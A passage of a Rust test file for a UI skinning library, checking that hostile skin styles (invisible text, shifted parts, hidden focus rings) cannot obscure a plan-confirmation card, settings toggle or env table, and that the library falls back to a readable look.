        "use \"own-act\" action=\"clipboard.copy\" args=\"{g.title}\"",
        "use \"own-copy\" v=\"{g.title}\"",
    ] {
        let b = bound_with(body).unwrap_or_else(|e| panic!("{body}: {e}"));
        assert!(copied(&b) > 0, "{body}");
    }
    // A property set twice is the last one to the binder, so to the loader too.
    for body in [
        "use \"own-copy\" v=\"{g.title}\" v=\"{'text'}\"",
        "use \"own-copy\" v=\"{g.title}\" v=\"{g.genre}\"",
        "use \"own-act\" action=\"clipboard.copy\" args=\"{g.title}\" args=\"text\"",
    ] {
        let mut f = base();
        append(&mut f, "components/stock.kdl", FORWARDERS);
        game_insert(&mut f, body);
        let pkg = skin_loose("other", f);
        assert!(
            pkg.report().findings().iter().any(|f| f.is_error()),
            "{body}"
        );
    }
}

// ---- what a skin can do to the card's text, controls and focus ----

/// The card of a skin with `styles` added, bound with a plan ready.
fn styled_card(styles: &str) -> Bound {
    let mut f = base();
    append(&mut f, "styles.kdl", &format!("\n{styles}\n"));
    with_plan(&skin("default", f), Some(a_plan(2)))
}

/// Every text node of the card: its style, and whether it holds `text`.
fn card_texts(b: &Bound) -> Vec<(String, gogo_skin::ir::TextStyle)> {
    let frame = b
        .tree
        .by_key(&format!("{}/frame", b.plans[0].key))
        .expect("frame");
    let mut out = Vec::new();
    let mut todo = vec![frame];
    while let Some(id) = todo.pop() {
        if let Some(Kind::Text { text, style }) = b.tree.get(id).map(|n| &n.kind) {
            out.push((text.clone(), style.clone()));
        }
        todo.extend_from_slice(b.tree.children(id));
    }
    out
}

fn frame_fill(b: &Bound) -> Option<Fill> {
    let frame = b
        .tree
        .by_key(&format!("{}/frame", b.plans[0].key))
        .expect("frame");
    b.tree.get(frame).and_then(|n| n.paint.fill.clone())
}

const BLACK: gogo_skin::ir::Color = gogo_skin::ir::Color([0, 0, 0, 255]);

#[test]
fn text_that_cannot_be_read_makes_the_whole_card_black_on_white() {
    // What the Default skin writes for the card, and what is put in its place.
    let (step, title, frame) = (
        (
            "style \"plan-step\" { color @text-md }",
            "style \"plan-step\" { color \"#ffffff00\" }",
        ),
        (
            "style \"plan-title\" { font-size 18; weight 700; color @text-hi }",
            "style \"plan-title\" { color \"#101010\" }",
        ),
        (
            "style \"plan-frame\" { fill @surface;",
            "style \"plan-frame\" { fill \"#101010\";",
        ),
    );
    let gradient = (
        "style \"plan-frame\" { fill @surface;",
        "style \"plan-frame\" { gradient linear 90 \"#000000\" \"#ffffff\";",
    );
    for swaps in [vec![step], vec![title, frame], vec![gradient]] {
        let mut f = base();
        for (from, to) in &swaps {
            rep(&mut f, "styles.kdl", from, to);
        }
        let b = with_plan(&skin("default", f), Some(a_plan(2)));
        assert!(
            card_texts(&b).iter().all(|(_, s)| s.color == BLACK),
            "{swaps:?}"
        );
        assert_eq!(
            frame_fill(&b),
            Some(Fill::Solid(gogo_skin::ir::Color::WHITE)),
            "{swaps:?}"
        );
    }
    // Readable as styled: the skin's own colours stay.
    let b = styled_card("");
    assert!(card_texts(&b).iter().any(|(_, s)| s.color != BLACK));
}

#[test]
fn card_text_always_wraps_in_full_and_a_part_cannot_cover_another() {
    let b = styled_card(
        "style \"plan-card.step\" { lines 1; tracking -3; line-height 0.5; h 1; max-h 1; margin -400 }\n\
         style \"plan-card.title\" { shadow 0 0 40 \"#000000\"; glow 30 \"#ff0000\"; blur-behind 30; margin -50 }",
    );
    for (text, style) in card_texts(&b) {
        assert!(style.wrap && style.max_lines == 0, "{text}");
        assert!(style.tracking >= 0.0, "{text}");
        assert!(style.line_height.is_none_or(|l| l >= 1.0), "{text}");
    }
    let frame = b
        .tree
        .by_key(&format!("{}/frame", b.plans[0].key))
        .expect("frame");
    let mut todo = vec![frame];
    while let Some(id) = todo.pop() {
        let n = b.tree.get(id).expect("node");
        let m = n.layout.margin;
        assert!([m.top, m.right, m.bottom, m.left].iter().all(|v| *v >= 0.0));
        assert!(n.paint.effects.iter().all(|e| !matches!(
            e,
            gogo_skin::ir::Effect::Shadow { .. }
                | gogo_skin::ir::Effect::Glow { .. }
                | gogo_skin::ir::Effect::BackdropBlur { .. }
        )));
        if matches!(n.kind, Kind::Text { .. }) {
            assert_eq!(n.layout.height, gogo_skin::ir::Dim::Auto);
            assert_eq!(n.layout.max_height, gogo_skin::ir::Dim::Auto);
        }
        todo.extend_from_slice(b.tree.children(id));
    }
}

#[test]
fn an_invisible_focus_paint_is_clamped_to_a_visible_ring() {
    let b = styled_card(
        "style \"plan-card.confirm\" { :focus { opacity 0; offset 900 900; ring 0 \"#00000000\"; fill \"#00000000\" } }",
    );
    let confirm = b
        .tree
        .get(b.plans[0].confirm.expect("confirm"))
        .expect("node");
    let focus = confirm.focus_paint.as_ref().expect("a focus paint");
    assert_eq!(focus.opacity, 1.0);
    assert_eq!(focus.offset, (0.0, 0.0));
    assert_eq!(focus.fill, confirm.paint.fill);
    let ring = focus.ring.expect("a ring");
    assert!(ring.width >= 2.0 && ring.color.0[3] == 255);
}

#[test]
fn the_card_shows_its_subject_and_that_the_plan_changed_and_keys_its_controls_by_plan() {
    let pkg = default_skin();
    let mut view = a_plan(1);
    view.changed = true;
    view.badge = Some("Destructive".to_owned());
    let scope = FixtureScope::new();
    let key = bind(&pkg, "game", &scope).plans[0].key.clone();
    let bound = |view: &gogo_skin::PlanView| {
        let mut lists = gogo_skin::Lists {
            height: 600.0,
            ..gogo_skin::Lists::default()
        };
        lists.plans.insert(key.clone(), view.clone());
        let ui = UiState::defaults(&pkg.manifest);
        let binding = Binding {
            scope: &scope,
            ui: &ui,
            mode: Mode::Dark,
            default: None,
        };
        pkg.bind_windowed("game", &binding, &lists).expect("binds")
    };
    let b = bound(&view);
    let lines = lower(&b);
    for want in [
        "example game",
        "the plan changed. check it again.",
        "destructive",
    ] {
        assert!(lines.iter().any(|t| t == want), "{want} in {lines:?}");
    }
    let first = b
        .tree
        .key(b.plans[0].confirm.expect("confirm"))
        .expect("key")
        .to_owned();
    view.serial = 2;
    let b = bound(&view);
    let second = b
        .tree
        .key(b.plans[0].confirm.expect("confirm"))
        .expect("key")
        .to_owned();
    assert_ne!(first, second);
}

#[test]
fn a_column_with_lines_1_cuts_its_template_text_and_one_without_does_not() {
    let mut f = base();
    game_insert(
        &mut f,
        "data-table label=\"Cut\" id=\"cut\" rows=\"{game.builds($id)}\" { col \"Cut\" \"{row.version}\" w=40 lines=1; col \"Whole\" \"{row.version}\" w=40; col \"\" { text \"{row.version}\" } }",
    );
    // Even where the cell's own style wraps.
    rep(
        &mut f,
        "styles.kdl",
        "style \"table-cell\" { padding 0 16; color @text-md }",
        "style \"table-cell\" { padding 0 16; color @text-md; text-wrap #true }",
    );
    let pkg = skin("default", f);
    let mut scope = FixtureScope::new();
    scope.set_route("game", Some(GAME_ID));
    let b = bind(&pkg, "shell", &scope);
    let table = b.tree.by_name("cut").expect("the table");
    let (mut cut, mut whole, mut bodies) = (0, 0, 0);
    for id in b.tree.iter().filter(|&id| {
        std::iter::successors(b.tree.parent(id), |&i| b.tree.parent(i)).any(|i| i == table)
    }) {
        let key = b.tree.key(id).unwrap_or("");
        let node = b.tree.get(id).expect("a node");
        let Kind::Text { style, .. } = &node.kind else {
            continue;
        };
        if !key.contains("/row#") {
            continue;
        }
        if key.ends_with("/0/text") {
            cut += 1;
            assert!(!style.wrap && style.max_lines == 1, "{key}: {style:?}");
            assert_eq!(node.layout.min_width, gogo_skin::ir::Dim::Px(0.0), "{key}");
        } else if key.ends_with("/1/text") {
            // As before `lines=1` existed: the cell's style, whole.
            whole += 1;
            assert!(style.wrap && style.max_lines == 0, "{key}: {style:?}");
            assert_ne!(node.layout.min_width, gogo_skin::ir::Dim::Px(0.0), "{key}");
        } else if key.contains("/2/") {
            // A cell body's own text keeps the style it was given.
            bodies += 1;
            assert!(style.wrap, "{key}: {style:?}");
        }
    }
    let rows = match call(&scope, "game.builds") {
        Value::List(l) => l.len(),
        other => panic!("builds: {other:?}"),
    };
    assert!(rows > 0, "no builds");
    assert_eq!((cut, whole, bodies), (rows, rows, rows));
}

#[test]
fn lines_on_a_column_is_only_1_and_only_with_a_template() {
    for (bad, why) in [
        ("col \"V\" \"{row.version}\" lines=2", "lines=1"),
        (
            "col \"V\" lines=1 { text \"{row.version}\" }",
            "needs a cell template",
        ),
        (
            "col \"V\" w=fit { text \"{row.version}\" }",
            "needs a cell template",
        ),
    ] {
        let mut f = base();
        game_insert(
            &mut f,
            &format!("data-table label=\"T\" rows=\"{{game.builds($id)}}\" {{ {bad} }}"),
        );
        let pkg = skin_loose("default", f);
        let said = pkg.report().to_string();
        assert!(said.contains(why), "{bad}: {said}");
    }
}

// ---- guarded widgets: lifted, and their own look held (S7) ----

/// Whether `id` is the root of a lifted subtree.
fn lifted(b: &Bound, id: NodeId) -> bool {
    matches!(b.tree.get(id).map(|n| n.drawn_by), Some(DrawnBy::App(p)) if p.lifted)
}

#[test]
fn the_card_the_switch_and_the_env_table_are_drawn_lifted() {
    let b = styled_card("");
    let frame = b
        .tree
        .by_key(&format!("{}/frame", b.plans[0].key))
        .expect("frame");
    assert!(lifted(&b, frame));
    let toggle = bind(&default_skin(), "settings", &reporting(true));
    let line = toggle.toggles[0].switch;
    let frame = toggle.tree.parent(line).expect("the toggle's frame");
    assert!(lifted(&toggle, frame));
    let game = bind(&default_skin(), "game", &FixtureScope::new());
    assert!(!game.reveals.is_empty());
    for r in &game.reveals {
        // The whole table, so nothing lies over a name; nothing in it on its own, so no
        // part of it is drawn over another.
        assert!(lifted(&game, r.frame));
        for part in [r.row, r.label, r.button, r.cell] {
            assert!(!lifted(&game, part));
        }
        assert_eq!(game.tree.parent(r.row), Some(r.frame));
    }
}

#[test]
fn effects_and_shapes_that_would_hide_the_card_s_text_make_it_black_on_white() {
    for style in [
        // Drawn over the fill and under the text, in about the text's colour.
        "style \"plan-card.frame\" { inner-shadow 0 0 200 \"#f0f0f0\" }",
        "style \"plan-card.confirm\" { reflection 90 1 }",
        "style \"plan-card.step\" { noise 1 }",
    ] {
        let b = styled_card(style);
        assert!(
            card_texts(&b).iter().all(|(_, s)| s.color == BLACK),
            "{style}"
        );
    }
    // A shape or a radius that would leave the text off its fill is a plain box.
    let b = styled_card(
        "style \"plan-card.confirm\" { shape \"circle\"; radius 400 }\n\
         style \"plan-card.title\" { bloom-text 40 \"#ff0000\"; weight 100; tracking 2; font-size 60 }",
    );
    let confirm = b
        .tree
        .get(b.plans[0].confirm.expect("confirm"))
        .expect("node");
    assert_eq!(confirm.paint.shape, gogo_skin::ir::Shape::Rect);
    assert!(confirm.paint.radius.iter().all(|r| *r <= 16.0));
    for (text, style) in card_texts(&b) {
        assert!(style.bloom.is_none(), "{text}");
        assert!(style.weight >= 300.0 && style.tracking <= 0.3, "{text}");
        assert!((11.0..=24.0).contains(&style.size), "{text}");
    }
}

#[test]
fn a_clear_frame_is_filled_with_what_is_under_it() {
    let mut f = base();
    rep(
        &mut f,
        "styles.kdl",
        "style \"plan-frame\" { fill @surface;",
        "style \"plan-frame\" {",
    );
    let b = with_plan(&skin("default", f), Some(a_plan(2)));
    let Some(Fill::Solid(c)) = frame_fill(&b) else {
        panic!("the frame is filled");
    };
    assert_eq!(c.0[3], 255);
    assert_ne!(
        c,
        gogo_skin::ir::Color::WHITE,
        "the page's colour, not the app's look"
    );
    assert!(card_texts(&b).iter().any(|(_, s)| s.color != BLACK));
}

/// The Default skin's game page with the env table's `part` styled by `style`.
fn styled_env(part: &str, style: &str) -> Bound {
    let mut f = base();
    append(
        &mut f,
        "styles.kdl",
        &format!("\nstyle \"t-part\" {{ {style} }}\n"),
    );
    rep(
        &mut f,
        "routes/game.kdl",
        r#"part "header" style="env-head""#,
        &format!(
            r#"part "header" style="env-head"
                        part "{part}" style="t-part""#
        ),
    );
    bind(&skin("default", f), "game", &FixtureScope::new())
}

/// The colour of the word of `node` or of the text `node` is, and its box's fill.
fn env_look(b: &Bound, node: NodeId) -> (gogo_skin::ir::Color, Option<Fill>) {
    let word = std::iter::once(&node)
        .chain(b.tree.children(node))
        .find_map(|id| match &b.tree.get(*id)?.kind {
            Kind::Text { style, .. } => Some(style.color),
            _ => None,
        });
    let fill = b.tree.get(node).and_then(|n| n.paint.fill.clone());
    (word.expect("a word"), fill)
}

/// Whether every table of `b` is in the app's own look: black on a white frame.
fn in_the_apps_own_look(b: &Bound) -> bool {
    let white = Some(Fill::Solid(gogo_skin::ir::Color::WHITE));
    let r = &b.reveals[0];
    let frame = b.tree.get(r.frame).and_then(|n| n.paint.fill.clone());
    frame == white && env_look(b, r.label).0 == BLACK && env_look(b, r.button).0 == BLACK
}

#[test]
fn a_look_that_could_hide_or_move_a_part_puts_the_whole_env_table_in_the_apps_look() {
    for (part, style) in [
        // Text nobody can see.
        ("name", "color \"#ffffff00\""),
        ("value", "color \"#ffffff00\""),
        ("reveal", "color \"#ffffff00\"; border 0 \"#00000000\""),
        ("name", "color \"#202020\"; fill \"#202020\""),
        // An inset shadow in the text's colour over the fill.
        (
            "name",
            "color \"#f0f0f0\"; fill \"#101010\"; inner-shadow 0 0 200 \"#f0f0f0\"",
        ),
        // A part moved off its place.
        ("name", "offset 0 40"),
        ("name", "margin -20 0 0 0"),
        ("name", "inset 20 0 0 0"),
        ("row", "margin -30 0 0 0"),
        ("source", "offset -200 0"),
        ("frame", "opacity 0.95"),
    ] {
        let b = styled_env(part, style);
        assert!(in_the_apps_own_look(&b), "{part}: {style}");
        let [said] = &b.look_fallbacks[..] else {
            panic!("{part}: {style}: {:?}", b.look_fallbacks);
        };
        assert_eq!((said.widget, said.part), ("env-table", part), "{style}");
    }
    // A readable one keeps the skin's look, the frame opaque.
    let b = bind(&default_skin(), "game", &FixtureScope::new());
    assert!(!in_the_apps_own_look(&b));
    assert!(b.look_fallbacks.is_empty(), "{:?}", b.look_fallbacks);
    let fill = b
        .tree
        .get(b.reveals[0].frame)
        .and_then(|n| n.paint.fill.clone());
    assert!(
        matches!(fill, Some(Fill::Solid(c)) if c.0[3] == 255 && c != gogo_skin::ir::Color::WHITE)
    );
}

#[test]
fn an_env_table_s_buttons_cast_only_a_small_shadow_and_its_other_parts_none() {
    use gogo_skin::ir::Effect;
    let big = "shadow 0 -16 16 \"#000000\" 4";
    let shadows = |b: &Bound, node: NodeId| -> Vec<(f32, f32, f32, f32)> {
        b.tree
            .get(node)
            .expect("node")
            .paint
            .effects
            .iter()
            .filter_map(|e| match e {
                Effect::Shadow {
                    dx,
                    dy,
                    blur,
                    spread,
                    ..
                } => Some((*dx, *dy, *blur, *spread)),
                _ => None,
            })
            .collect()
    };
    let b = styled_env("reveal", big);
    assert_eq!(
        shadows(&b, b.reveals[0].button),
        [(0.0, 0.0, 4.0, 1.0)],
        "under the names, a button reaches little and not upward"
    );
    let b = styled_env("name", big);
    assert_eq!(shadows(&b, b.reveals[0].label), []);
    let b = styled_env("row", big);
    assert_eq!(shadows(&b, b.reveals[0].row), []);
    let b = styled_env("frame", big);
    assert_eq!(shadows(&b, b.reveals[0].frame), [(0.0, -16.0, 16.0, 4.0)]);
}

#[test]
fn a_card_s_controls_keep_their_focus_rings_apart() {
    let b = styled_card("style \"plan-card.actions\" { gap 0 }");
    let confirm = b.plans[0].confirm.expect("confirm");
    let actions = b.tree.parent(confirm).expect("the actions");
    let l = &b.tree.get(actions).expect("node").layout;
    assert!(l.column_gap >= 6.0 && l.row_gap >= 6.0, "{l:?}");
}

#[test]
fn a_card_in_the_apps_look_does_not_use_the_skins_focus_look() {
    // Text that doesn't show puts the card in the app's look, on a white ground.
    let mut f = base();
    rep(
        &mut f,
        "styles.kdl",
        "style \"plan-step\" { color @text-md }",
        "style \"plan-step\" { color \"#ffffff00\" }",
    );
    append(
        &mut f,
        "styles.kdl",
        "\nstyle \"plan-card.confirm\" { :focus { ring 2 \"#ffffff\" } }\n",
    );
    let b = with_plan(&skin("default", f), Some(a_plan(2)));
    assert!(!b.look_fallbacks.is_empty());
    let confirm = b
        .tree
        .get(b.plans[0].confirm.expect("confirm"))
        .expect("node");
    let focus = confirm.focus_paint.as_ref().expect("a focus paint");
    assert_eq!(focus.ring.expect("a ring").color, BLACK);
}

#[test]
fn a_guarded_widgets_letters_are_stretched_a_little_at_most() {
    for (said, held) in [(25, 75.0), (200, 125.0)] {
        let b = styled_env("name", &format!("stretch {said}"));
        let label = b.tree.get(b.reveals[0].label).expect("node");
        let Kind::Text { style, .. } = &label.kind else {
            panic!("not a text");
        };
        assert_eq!(style.width, held);
    }
}

#[test]
fn a_toggle_that_is_not_fully_opaque_is_in_the_apps_own_look() {
    let faded = |opacity: &str| {
        let mut f = base();
        append(
            &mut f,
            "styles.kdl",
            &format!("\nstyle \"setting-toggle.label\" {{ opacity {opacity} }}\n"),
        );
        bind(&skin("default", f), "settings", &reporting(true))
    };
    assert!(faded("1").look_fallbacks.is_empty());
    let b = faded("0.9");
    let [said] = &b.look_fallbacks[..] else {
        panic!("{:?}", b.look_fallbacks);
    };
    assert_eq!((said.widget, said.part), ("setting-toggle", "label"));
}
